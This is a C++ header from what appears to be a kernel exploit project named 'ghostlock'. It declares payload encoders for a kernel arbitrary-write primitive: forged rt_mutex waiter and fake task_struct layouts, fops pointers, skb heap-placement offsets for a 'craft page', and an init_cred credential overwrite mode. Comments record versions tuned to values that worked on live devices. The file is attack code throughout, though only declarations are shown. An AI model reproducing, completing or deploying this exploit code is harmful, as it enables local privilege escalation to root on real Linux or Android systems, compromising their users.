#ifndef PAYLOAD_BUILDER_H
#define PAYLOAD_BUILDER_H

#include <cstddef>
#include <cstdint>


#include <cstddef>
#include <cstdint>
#include <span>
#include <type_traits>

namespace ghostlock::memory {
    /* Immutable description of one kernel write. `preserve_child` selects the
 * one-child erase layout; false selects the leaf/zero layout. */
    enum class WriteMode : int32_t {
        Disabled = 0,
        Zero = 1,
        Credential = 2,
    };

    struct WriteRequest final {
        std::uintptr_t target = 0;
        WriteMode mode = WriteMode::Disabled;
        bool preserve_child = false;

        [[nodiscard]] static constexpr WriteRequest make(std::uintptr_t target,
                                                         WriteMode mode,
                                                         bool leaf) noexcept {
            return WriteRequest{target, mode, !leaf};
        }
    };

    struct PayloadWriteLayout final {
        std::uintptr_t parent = 0;
        std::uintptr_t right = 0;
        std::uintptr_t left = 0;
        std::uintptr_t fops = 0;
        bool needs_credential_copy = false;
    };

    static_assert(std::is_standard_layout_v<WriteRequest>);
    static_assert(std::is_trivially_copyable_v<WriteRequest>);
    static_assert(offsetof(WriteRequest, target) == 0);
    static_assert(offsetof(WriteRequest, mode) == sizeof(std::uintptr_t));
    static_assert(std::is_standard_layout_v<PayloadWriteLayout>);
    static_assert(std::is_trivially_copyable_v<PayloadWriteLayout>);

    /* Fixed payload fragment sizes shared by the encoders and their callers. */
    inline constexpr std::size_t kCompactWaiterBytes = 0x30;

    /* Design L alias craft page element offsets (data/alias-delivery-plan.md
 * §2.3): prepare_skb_payload's buffer placement shifted by the frag copy bias
 * (buffer[0xE80+i] lands at page[i]). Static-asserted in payload_builder.cpp. */
    inline constexpr std::size_t kAliasLockPageOff = 0x000;
    inline constexpr std::size_t kAliasFopsPageOff = 0x100;
    inline constexpr std::size_t kAliasCredPageOff = 0x200;
    inline constexpr std::size_t kAliasW0PageOff = 0x300;
    inline constexpr std::size_t kAliasRightPageOff = 0x3C0;
    inline constexpr std::size_t kAliasLeftPageOff = 0x3E0;
    inline constexpr std::size_t kAliasFakeTaskPageOff = 0x400;

    /* Bounds-checked encoders. They return false without modifying memory when
 * the destination cannot contain every field required by the layout. */
    [[nodiscard]] bool encode_compact_waiter(
        std::span<std::byte> waiter, const WriteRequest &request,
        const PayloadWriteLayout &layout) noexcept;

    /* Explicit inputs for the Design L alias craft page builder (see
 * data/alias-delivery-plan.md): everything prepare_skb_payload derives from
 * the session/profile, passed in so the encoder stays pure and host-testable.
 * The fake_lock/w0/task addresses are NOT inputs: they are craft_alias plus
 * the fixed page offsets (LOCK@+0, W0@+0x300, FAKE_TASK@+0x400). */
    struct AliasCraftInputs {
        std::uintptr_t craft_alias = 0;   /* linear alias of the craft page */
        std::uintptr_t init_cred_alias = 0; /* data_alias(init_cred image)   */
        /* v18.21: waiter_task/task_group/pi_top_task must be the fake_task
         * address (craft_alias + kAliasFakeTaskPageOff) — the probe-proven
         * values. The old slide_init_task()/slide_root_task_group() are
         * image-phys aliases and kernel_phys_load is wrong in vivo
         * (v18.20). */
        std::uintptr_t waiter_task = 0;   /* craft fake_task (see v18.21)     */
        std::uintptr_t task_group = 0;    /* craft fake_task (see v18.21)     */
        std::uintptr_t pi_top_task = 0;   /* craft fake_task (see v18.21)     */
        /* task_struct field offsets for the compact (profile-driven) layout. */
        std::uint32_t ft_prio_off = 0, ft_nprio_off = 0, ft_tg_off = 0;
        std::uint32_t ft_pi_lock_off = 0, ft_pi_wait_off = 0;
        std::uint32_t ft_pi_top_off = 0, ft_pi_blocked_off = 0;
        std::int32_t compact = 0;             /* has_compact_waiter()       */
        bool legacy_waiter_layout = false;    /* meta.kernel_major == 4     */
        /* Device defaults from kernel/constants.hpp (FAKE_TASK_PRIO /
         * FAKE_WAITER_PRIO); passed in to keep this unit free of the
         * TARGET_CONFIG_H include chain. */
        std::uint32_t fake_task_prio = 0;
        std::uint32_t fake_waiter_prio = 0;
    };

    /* Build the one-page Design L craft image into @page (exactly one 4KB
 * page, everything outside the planted elements left zero — the landing
 * detector polls the first qword, which the zeroed LOCK spinlock keeps at 0).
 * Element placement mirrors prepare_skb_payload with SKB_DATA_DELTA = 0
 * (LOCK@0x000, FOPS@0x100, CRED@0x200, W0@0x300, RIGHT@0x3C0, LEFT@0x3E0,
 * FAKE_TASK@0x400). Returns the resolved layout via @layout_out so the caller
 * can arm heap.current.fake_* from the same words. Returns false without
 * touching @page when the profile offsets cannot fit the page. */
    [[nodiscard]] int32_t build_alias_craft_page(
        unsigned char *page, size_t page_size, const WriteRequest &request,
        const AliasCraftInputs &inputs, PayloadWriteLayout *layout_out);

    [[nodiscard]] bool encode_multicast_waiter(
        std::span<std::byte> buffer, std::size_t waiter_offset,
        std::size_t task_offset, std::size_t lock_offset, std::uintptr_t fake_task,
        std::uintptr_t fake_lock) noexcept;
} // namespace ghostlock::memory

namespace ghostlock::memory {
    /* Resolve the request-dependent words shared by the three route encoders. */
    PayloadWriteLayout payload_write_layout(
        const WriteRequest *request, uintptr_t page_base,
        uintptr_t default_fops, uintptr_t credential_fops,
        uintptr_t init_cred_alias);

    /* Encode the route-neutral compact waiter write arm. Value writes always use
 * {pc=value,right=0,left=target}; leaf writes use {pc=target-8,0,0}. */
    void build_compact_waiter_payload(
        unsigned char *waiter, const WriteRequest *request,
        const PayloadWriteLayout *layout);

    int32_t payload_write_layout_matches_request(
        const WriteRequest *request, const PayloadWriteLayout *layout);

    int32_t payload_write_layout_accepts_page(
        const WriteRequest *request, const PayloadWriteLayout *layout);

    void build_multicast_waiter_payload(
        unsigned char *buffer, size_t waiter_offset, size_t task_offset,
        size_t lock_offset, uintptr_t fake_task, uintptr_t fake_lock);

    /* Fixed request/layout vectors, including the upstream unified compact arm. */
    int32_t payload_builder_fixed_vector_test(void);
} // namespace ghostlock::memory

#endif
